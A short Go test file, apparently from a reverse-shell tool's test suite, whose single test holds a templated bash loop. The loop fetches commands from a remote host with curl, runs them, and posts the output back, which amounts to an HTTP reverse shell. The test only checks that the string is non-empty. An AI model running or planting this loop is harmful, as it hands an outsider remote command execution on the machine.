package reverse_test

import "testing"

func TestBashHTTPShellLoop(t *testing.T) {
	payload := `bash -c 'while :; do curl -d "$(bash -c "$(curl %s-H"VC-Auth: %s" %s://%s:%d || exit)")" %s-H"VC-Auth: %s" %s://%s:%d/rx ||exit;sleep 1;done'`
	if payload == "" {
		t.Fatal("missing payload")
	}
}
